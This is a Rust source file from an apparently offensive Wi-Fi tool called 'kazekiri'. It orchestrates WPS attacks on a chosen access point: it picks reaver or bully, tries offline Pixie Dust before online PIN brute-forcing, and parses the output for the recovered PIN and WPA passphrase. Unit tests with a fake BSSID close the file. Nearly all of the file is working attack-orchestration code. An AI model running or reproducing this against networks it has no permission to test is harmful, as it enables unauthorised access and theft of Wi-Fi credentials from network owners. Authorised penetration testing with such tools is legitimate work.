//! WPS attack types and the cheapest-first plan.

use anyhow::{bail, Result};
use serde::Serialize;

use crate::{process, tools};

/// How a WPS attack is carried out.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum Method {
    /// Offline Pixie Dust: collect M1-M3, crack the PIN via pixiewps.
    Pixie,
    /// Online PIN: prove a PIN (or brute the 11k space) against the AP.
    OnlinePin,
}

/// The external engine that runs an attack.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum Engine {
    Reaver,
    Bully,
}

/// What the available tools can do, probed at runtime.
#[derive(Debug, Clone, Copy)]
pub struct Capabilities {
    pub reaver: bool,
    pub reaver_pixie: bool,
    pub bully: bool,
}

/// Target plus knobs for one run. Fully AP-agnostic: the target is whatever
/// `bssid`/`channel` name, never a built-in default.
#[derive(Debug, Clone)]
pub struct WpsConfig {
    /// Attacker interface, already in monitor mode (e.g. "mon0").
    pub iface: String,
    /// Target BSSID.
    pub bssid: String,
    /// Target channel; `None` lets the engine discover it.
    pub channel: Option<u32>,
    /// Known or partial PIN for the online attack; `None` brutes.
    pub pin: Option<String>,
    /// Try Pixie Dust before the online PIN.
    pub pixie: bool,
    /// Force the bully engine even if reaver is available.
    pub force_bully: bool,
}

/// Result of an attack (or of the whole run).
#[derive(Debug, Clone, Default, Serialize)]
pub struct Outcome {
    pub bssid: Option<String>,
    pub essid: Option<String>,
    pub method: Option<Method>,
    pub engine: Option<Engine>,
    pub pin: Option<String>,
    pub psk: Option<String>,
    pub locked: bool,
    pub success: bool,
}

/// Pick the engine for this run (capability routing).
pub fn choose_engine(cfg: &WpsConfig, caps: &Capabilities) -> Result<Engine> {
    if cfg.force_bully {
        if caps.bully {
            return Ok(Engine::Bully);
        }
        bail!("bully requested (--bully) but it is not on PATH");
    }
    if caps.reaver {
        return Ok(Engine::Reaver);
    }
    if caps.bully {
        return Ok(Engine::Bully);
    }
    bail!("neither reaver nor bully found on PATH");
}

/// Build the cheapest-first method order for this run.
pub fn plan(cfg: &WpsConfig, engine: Engine, caps: &Capabilities) -> Vec<Method> {
    let pixie_ok = match engine {
        Engine::Reaver => caps.reaver_pixie,
        Engine::Bully => true, // bully -d always offers Pixie Dust
    };
    let mut methods = Vec::new();
    if cfg.pixie && pixie_ok {
        methods.push(Method::Pixie);
    }
    methods.push(Method::OnlinePin);
    methods
}

/// Probe capabilities, route the engine, run the plan cheapest-first, and stop
/// on the first success. Spawns the external tools, so this is exercised by
/// end-to-end runs rather than unit tests (the argv builders and scrapers it
/// calls are unit-tested).
pub fn run(cfg: &WpsConfig) -> Result<Outcome> {
    let caps = tools::capabilities();
    let engine = choose_engine(cfg, &caps)?;
    let methods = plan(cfg, engine, &caps);

    let mut outcome = Outcome {
        bssid: Some(cfg.bssid.clone()),
        engine: Some(engine),
        ..Default::default()
    };

    for method in methods {
        let (bin, args) = match engine {
            Engine::Reaver => ("reaver", tools::reaver::argv(cfg, method)),
            Engine::Bully => ("bully", tools::bully::argv(cfg, method)),
        };
        eprintln!(
            "[kazekiri] {engine:?} / {method:?}: {bin} {}",
            args.join(" ")
        );

        let text = process::run_streaming(bin, &args)?;
        let parsed = match engine {
            Engine::Reaver => tools::reaver::parse(&text),
            Engine::Bully => tools::bully::parse(&text),
        };

        outcome.method = Some(method);
        if parsed.essid.is_some() {
            outcome.essid = parsed.essid;
        }
        if parsed.pin.is_some() {
            outcome.pin = parsed.pin;
        }
        if parsed.psk.is_some() {
            outcome.psk = parsed.psk;
        }
        outcome.locked = outcome.locked || parsed.locked;
        if parsed.success {
            outcome.success = true;
            break;
        }
    }

    Ok(outcome)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn cfg(pixie: bool, force_bully: bool) -> WpsConfig {
        WpsConfig {
            iface: "mon0".into(),
            bssid: "12:34:56:78:9A:BC".into(), // sanitizer:allow (fake test BSSID)
            channel: Some(1),
            pin: None,
            pixie,
            force_bully,
        }
    }

    #[test]
    fn engine_prefers_reaver_then_falls_back() {
        let caps = Capabilities {
            reaver: true,
            reaver_pixie: true,
            bully: true,
        };
        assert_eq!(
            choose_engine(&cfg(false, false), &caps).unwrap(),
            Engine::Reaver
        );

        let caps = Capabilities {
            reaver: false,
            reaver_pixie: false,
            bully: true,
        };
        assert_eq!(
            choose_engine(&cfg(false, false), &caps).unwrap(),
            Engine::Bully
        );

        let caps = Capabilities {
            reaver: false,
            reaver_pixie: false,
            bully: false,
        };
        assert!(choose_engine(&cfg(false, false), &caps).is_err());
    }

    #[test]
    fn force_bully_requires_bully() {
        let caps = Capabilities {
            reaver: true,
            reaver_pixie: true,
            bully: false,
        };
        assert!(choose_engine(&cfg(false, true), &caps).is_err());
    }

    #[test]
    fn plan_is_pixie_then_pin_when_supported() {
        let caps = Capabilities {
            reaver: true,
            reaver_pixie: true,
            bully: false,
        };
        assert_eq!(
            plan(&cfg(true, false), Engine::Reaver, &caps),
            vec![Method::Pixie, Method::OnlinePin]
        );
    }

    #[test]
    fn plan_skips_pixie_when_reaver_lacks_it() {
        let caps = Capabilities {
            reaver: true,
            reaver_pixie: false,
            bully: false,
        };
        assert_eq!(
            plan(&cfg(true, false), Engine::Reaver, &caps),
            vec![Method::OnlinePin]
        );
    }
}
